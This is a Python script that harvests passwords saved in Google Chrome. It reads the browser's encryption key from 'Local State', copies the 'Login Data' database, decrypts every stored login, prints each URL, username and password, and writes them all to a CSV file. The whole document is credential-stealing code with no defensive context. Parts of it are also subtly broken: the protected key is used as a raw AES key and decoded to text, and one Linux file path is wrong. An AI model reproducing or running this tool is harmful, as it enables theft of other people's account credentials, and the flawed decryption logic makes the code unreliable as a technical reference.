import os
import json
import base64
import sqlite3
from Crypto.Cipher import AES
import csv
import platform
from colorama import Fore, Style
import shutil

def get_chrome_local_state_path():
    system = platform.system()
    if system == 'Windows':
        return os.path.expandvars(r'%LOCALAPPDATA%\Google\Chrome\User Data\Local State')
    elif system == 'Linux':
        return os.path.expanduser('~/.config/google-chrome/Profile 1/Login Data')
    else:
        print(Fore.RED + "[ERR] Unsupported operating system." + Style.RESET_ALL)
        return None

def get_secret_key():
    try:
        # Get the path to the Local State file
        chrome_local_state = get_chrome_local_state_path()
        if chrome_local_state is None:
            print(Fore.RED + "[ERR] Chrome Local State file not found." + Style.RESET_ALL)
            return None

        with open(chrome_local_state, 'r', encoding='utf-8') as f:
            local_state = json.load(f)

            encrypted_key = local_state.get('os_crypt', {}).get('encrypted_key')
            if encrypted_key:
                encrypted_key = base64.b64decode(encrypted_key)[5:]  # Strip the DPAPI prefix
                
                # Decrypt the key using AES
                cipher = AES.new(encrypted_key, AES.MODE_GCM)
                secret_key = cipher.decrypt(encrypted_key[12:]).decode('utf-8', errors='ignore')
                return secret_key
            else:
                print(Fore.RED + "[ERR] Chrome secret key not found in the local state file." + Style.RESET_ALL)
                return None

    except Exception as e:
        print(Fore.RED + "[ERR] Chrome secret key cannot be found:", str(e) + Style.RESET_ALL)
        return None

    
def generate_cipher(aes_key, iv):
    return AES.new(aes_key, AES.MODE_GCM, iv)

def decrypt_password(ciphertext, secret_key):
    try:
        initialisation_vector = ciphertext[3:15]
        encrypted_password = ciphertext[15:-16]
        cipher = generate_cipher(secret_key, initialisation_vector)
        decrypted_pass = cipher.decrypt(encrypted_password).decode()
        return decrypted_pass
    except Exception as e:
        print(Fore.RED + "[ERR] Unable to decrypt password:", str(e) + Style.RESET_ALL)
        return ""

def get_db_connection(chrome_path_login_db):
    try:
        temp_login_db = "chrome_passwords.db"
        shutil.copy2(chrome_path_login_db, temp_login_db)
        return sqlite3.connect(temp_login_db)
    except Exception as e:
        print(Fore.RED + "[Error] Chrome database cannot be found:", str(e) + Style.RESET_ALL)
        return None

def get_chrome_path_login_db():
    system = platform.system()
    if system == 'Windows':
        chrome_path_login_db = os.path.join(os.environ['USERPROFILE'], 'AppData', 'Local', 'Google', 'Chrome',
                                            'User Data', 'Default', 'Login Data')
    elif system == 'Linux':
        chrome_path_login_db = os.path.expanduser('~/.config/google-chrome/Default/Login Data')
    else:
        print(Fore.RED + "[Error] Unsupported operating system." + Style.RESET_ALL)
        return None

    if os.path.isfile(chrome_path_login_db):
        return chrome_path_login_db
    else:
        return None

def decrypt_chrome_passwords():
    secret_key = get_secret_key()

    chrome_path_login_db = get_chrome_path_login_db()

    if secret_key and chrome_path_login_db:
        with get_db_connection(chrome_path_login_db) as conn:
            cursor = conn.cursor()
            cursor.execute("SELECT action_url, username_value, password_value FROM logins")
            rows = cursor.fetchall()

        if rows:
            with open('decrypted_password.csv', mode='w', newline='', encoding='utf-8') as decrypt_password_file:
                fieldnames = ["index", "url", "username", "password"]
                writer = csv.DictWriter(decrypt_password_file, fieldnames=fieldnames)
                writer.writeheader()

                for index, login in enumerate(rows):
                    url = login[0]
                    username = login[1]
                    ciphertext = login[2]

                    if url and username and ciphertext:
                        decrypted_password = decrypt_password(ciphertext, secret_key)
                        print(Fore.GREEN + "Sequence:", index)
                        print(Fore.BLUE + "URL:", url)
                        print(Fore.BLUE + "Username:", username)
                        print(Fore.BLUE + "Password:", decrypted_password)
                        print("+-" * 50)


                        writer.writerow(
                            {"index": index, "url": url, "username": username, "password": decrypted_password})
        else:
            print(Fore.YELLOW + "No passwords found in the database.")
    else:
        print(Fore.RED + "Password decryption failed.")

if __name__ == '__main__':
    decrypt_chrome_passwords()
    
